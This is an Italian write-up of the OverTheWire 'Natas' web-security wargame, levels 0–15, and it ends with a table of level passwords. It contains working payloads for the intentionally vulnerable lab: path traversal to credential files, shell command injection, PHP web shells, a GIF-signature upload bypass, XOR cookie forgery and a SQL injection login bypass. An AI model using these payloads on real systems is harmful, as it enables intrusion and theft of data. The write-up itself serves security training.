---
title: 'Writeup di "Natas" (OverTheWire)'
date: 2021-10-09T00:00:00+02:00
categories: ["over-the-wire"]
art: "?!"
---

## DISCLAIMER

_Perché non è un vero writeup se non inizia con un disclaimer._\
\
Questo writeup non vuole rovinare il gioco a nessuno. Le password sono omesse in tutto il documento e pubblicate in una tabella che trovi in fondo alla pagina.\
Se non hai ancora provato a risolvere il gioco per conto tuo, prova a seguire i suggerimenti nei prossimi paragrafi prima di prendere la via facile.\
\
_Link al [gioco](https://overthewire.org/wargames/natas/)._

## IL FILO ROSSO

Usare la console è sempre la prima cosa da fare. Dà suggerimenti, informazioni e a volte direttamente la password! \
Quando esplori un sito, per accedere a file, cartelle e quant'altro puoi semplicemente aggiungere il percorso all'URL. È davvero importante per battere il gioco! \
Per intercettare le richieste e modificarle uso `burpsuite` (l'edizione gratuita basta e avanza), ma anche gli strumenti del browser potrebbero bastare.

## SOLUZIONI SENZA SPOILER

# Natas 0:

Vai su http://natas0.natas.labs.overthewire.org/ e inserisci le credenziali fornite per il livello 0.

# Natas 0 -> Natas 1:

Ispezionando la pagina si trovano tutti gli indizi... e anche di più!

# Natas 1 -> Natas 2:

Come sopra. Basta trovare un altro modo per aprire i developer tools.

# Natas 2 -> Natas 3:

Sulla pagina principale non c'è davvero niente. Solo un indizio: un files/pixel.png. Indovina un po': è un pixel. Interessantissimo. La cosa particolare è che l'immagine sta in una cartella chiamata "files". Chissà cosa c'è nella stessa directory...

# Natas 3 -> Natas 4:

Stavolta sulla pagina non viene renderizzato proprio niente di utile. Però nel codice sorgente c'è un commento molto interessante:

```html
<!-- No more information leaks!! Not even Google will find it this time... -->
```

Interessante davvero. Perché stavolta Google non dovrebbe trovarlo? Controlliamo il posto dove si può dire a Google di non cercare qualcosa: `robots.txt`. L'unica cartella esclusa è una roba chiamata `/s3cr3t/`...

# Natas 4 -> Natas 5:

Questo è stato strano. Bisogna modificare un header della richiesta per far credere al livello che arrivi da Natas 5. Usa il tag `Refer:` 😉

# Natas 5 -> Natas 6:

Simile al precedente. Controlla l'header della richiesta e fai login!

# Natas 6 -> Natas 7:

Allora... La prima cosa da fare è proprio `View sourcecode`. C'è qualcosa che non compare nell'HTML visto dai Developer Tools: una direttiva `#include`. Provando ad aprire il file esce una pagina bianca. Ma l'HTML è davvero solo un head e un body vuoti?

# Natas 7 -> Natas 8:

Ai fini della soluzione i due link sono praticamente uguali. Ispezionando l'HTML di destinazione si vede un suggerimento nei commenti che quasi regala la soluzione:

```html
<!--hint: password for webuser natas8 is in /etc/natas_webpass/natas8-->
```

Ora, provando ad accedere direttamente alla cartella si ottiene un 404 (not found). Dobbiamo accedere a quel file in qualche modo. Torniamo ai link `home` e `about`: puntano a qualcosa di particolare, una query (index.php?page=<home|about>). Possiamo provare a sfruttarla impostando il parametro a `/etc/natas_webpass/natas8`. Broken pipe. Però non è un 404. \
In pratica quel percorso non è tra quelli inclusi. Ma tra quelli inclusi c'è `.`. Proviamo a risalire fino a `/` concatenando quanti più `../` possibile prima del nostro obiettivo: `../../../../../../../etc/natas_webpass/natas8` funziona!

# Natas 8 -> Natas 9:

Questo è divertente. Guarda nel codice sorgente. C'è un secret codificato. In pratica bisogna trovare la stringa che, codificata con la funzione `encodeSecret`, è uguale al secret. Basta rifare la codifica del secret passo per passo e vedere cosa succede.

# Natas 9 -> Natas 10:

La nostra prima code injection. Come sempre, `View sourcecode`. A un certo punto viene chiamata la funzione php `passthru` _senza il minimo controllo sull'input_. Mettiamo qualche comando nella casella di ricerca e vediamo che succede. Proviamo con `yo yo ; whoami #`. Il comando whoami funziona. Chissà a cosa ci può servire. Magari a un cat su qualche password...

# Natas 10 -> Natas 11:

Simile alla sfida precedente. Stavolta non possiamo usare ;, \| o &. Possiamo usare `grep` per stampare il contenuto di un file. Passiamo una wildcard (`.*`) e il file che vogliamo controllare (`/etc/natas_webpass/natas11`)...

# Natas 11 -> Natas 12:

Il più difficile finora. Facciamo `view sourcecode`. Ci sono alcune cose che è fondamentale studiare e capire:

```php
<?
function xor_encrypt($in) {
    $key = '<censored>';
    $text = $in;
    $outText = '';

    // Iterate through each character
    for($i=0;$i<strlen($text);$i++) {
    $outText .= $text[$i] ^ $key[$i % strlen($key)];
    }

    return $outText;
}
?>
```

La cifratura XOR è un tipo di cifrario additivo. Significa che, con questo algoritmo, queste proprietà valgono sempre:

1. TESTO IN CHIARO **XOR** CHIAVE = TESTO CIFRATO
2. TESTO CIFRATO **XOR** CHIAVE = TESTO IN CHIARO
3. TESTO IN CHIARO **XOR** TESTO CIFRATO = CHIAVE

Per risolvere il problema **DOBBIAMO** ricavare la chiave in qualche modo. Possiamo usare la proprietà 3, visto che un dato in chiaro ce l'abbiamo già: il nostro cookie!

```php
$defaultdata = array( "showpassword"=>"no", "bgcolor"=>"#ffffff");
```

Se intercettiamo la richiesta, nell'header troviamo il dato cifrato:

```text
ClVLIh4ASCsCBE8lAxMacFMZV2hdVVotEhhUJQNVAmhSEV4sFxFeaAw=
```

Se applichiamo l'algoritmo usando l'array codificato con `json_encode` (_qui qualche tentativo a vuoto, colpa mia: è una richiesta, per forza è un json!_) e il nostro dato cifrato decodificato da base64 (_se in fondo a una stringa trovi un carattere `=`, puoi quasi sempre stare certo che sia in base64_), ricaviamo facilmente la chiave:

```php
<?
function xor_encrypt($in) {
    $key = json_encode(array( "showpassword"=>"yes", "bgcolor"=>"#ffffff"));
    $text = $in;
    $outText = '';

    // Iterate through each character
    for($i=0;$i<strlen($text);$i++) {
        $outText .= $text[$i] ^ $key[$i % strlen($key)];
    }

    return $outText;
}

echo xor_encrypt(base64_decode("ClVLIh4ASCsCBE8lAxMacFMZV2hdVVotEhhUJQNVAmhSEV4sFxFeaAw="));
?>

Output: qw8Jqw8Jqw8Jqw8Jq
```

Ecco la nostra chiave: `qw8J`! \
Ora possiamo creare il cookie da iniettare nell'header della richiesta:

```php
<?
function xor_encrypt($in) {
    $key = "qw8J";
    $text = $in;
    $outText = '';

    // Iterate through each character
    for($i=0;$i<strlen($text);$i++) {
        $outText .= $text[$i] ^ $key[$i % strlen($key)];
    }

    return $outText;
}

echo base64_encode(xor_encrypt(json_encode(array("showpassword"=>"yes", "bgcolor"=>"#ffffff"))));
?>

Output: ClVLIh4ASCsCBE8lAxMacFMOXTlTWxooFhRXJh4FGnBTVF4sFxFeLFMK
```

Fatta. Avanti col livello 12!

# Natas 12 -> Natas 13:

Questa sfida insegna che è sbagliato permettere l'upload di file senza i controlli giusti. In pratica basta creare uno script PHP come questo:
```php
<?
passthru("cat /etc/natas_webpass/natas13");
?>
```
L'ho chiamato "test.php". Fatto questo, carica il file sul sito e intercetta la richiesta, cambiando in PHP l'estensione generata a caso. \
\
_Per la cronaca: volendo la massima flessibilità e lanciare una vera shell, avremmo potuto usare invece ```<?passthru($_GET["cmd"]);?>``` e passare i comandi come parametri._

# Natas 13 -> Natas 14:

Dobbiamo far credere allo script php che il codice che stiamo caricando sia davvero un'immagine. Cercando come funziona la funzione `exif_imagetype()` salta fuori qualcosa di particolare. Dalla [documentazione ufficiale](https://www.php.net/manual/en/function.exif-imagetype.php):
```
exif_imagetype() reads the first bytes of an image and checks its signature.

exif_imagetype() can be used to avoid calls to other exif functions with unsupported file types or in conjunction with $_SERVER['HTTP_ACCEPT'] to check whether or not the viewer is able to see a specific image in the browser. 
```

Quindi controlla solo i primi byte di un'immagine per verificarne la signature. Che furbata, eh? \
Cerchiamo online delle [signature valide](https://www.garykessler.net/library/file_sigs.html) per i file immagine. Le più facili da mettere nel codice sono quelle delle GIF. \
Creiamo un nuovo `test.php`, ma stavolta cambiamo i primi byte del file con quelli di una signature valida:
```php
GIF87a
<?
passthru($_GET["cmd"]);
?>
```
Poi rifacciamo quello che abbiamo fatto finora...

# Natas 14 -> Natas 15:

SQL Injection? SQL Injection. Lo username deve essere `a" OR 1=1 #`. La sanificazione dell'input è **DAVVERO** importante!

## PASSWORD (SPOILER)

_Ti avevo avvisato. Torna su o ammetti la sconfitta._\
\
_Volevi battere Natas, ma ti è rimasto Nada._\
\
_Come desideri._

| Level            | Password                         |
| ---------------- | -------------------------------- |
| Lev 0            | natas0                           |
| Lev 0 -> Lev 1   | gtVrDuiDfck831PqWsLEZy5gyDz1clto |
| Lev 1 -> Lev 2   | ZluruAthQk7Q2MqmDeTiUij2ZvWy2mBi |
| Lev 2 -> Lev 3   | sJIJNW6ucpu6HPZ1ZAchaDtwd7oGrD14 |
| Lev 3 -> Lev 4   | Z9tkRkWmpt9Qr7XrR5jWRkgOU901swEZ |
| Lev 4 -> Lev 5   | iX6IOfmpN7AYOQGPwtn3fXpbaJVJcHfq |
| Lev 5 -> Lev 6   | aGoY4q2Dc6MgDq4oL4YtoKtyAg9PeHa1 |
| Lev 6 -> Lev 7   | 7z3hEENjQtflzgnT29q7wAvMNfZdh0i9 |
| Lev 7 -> Lev 8   | DBfUBfqQG69KvJvJ1iAbMoIpwSNQ9bWe |
| Lev 8 -> Lev 9   | W0mMhUcRRnG8dcghE4qvk3JA9lGt8nDl |
| Lev 9 -> Lev 10  | nOpp1igQAkUzaI1GUUjzn1bFVj7xCNzu |
| Lev 10 -> Lev 11 | U82q5TCMMQ9xuFoI3dYX61s7OZD9JKoK |
| Lev 11 -> Lev 12 | EDXp0pS26wLKHZy1rDBPUZk0RKfLGIR3 |
| Lev 12 -> Lev 13 | jmLTY0qiPZBbaKc9341cqPQZBJv7MQbY |
| Lev 13 -> Lev 14 | Lg96M10TdfaPyVBkJdjymbllQ5L6qdl1 |
| Lev 14 -> Lev 15 | AwWj0w5cvxrZiONgZ9J5stNVkmxdk39J |
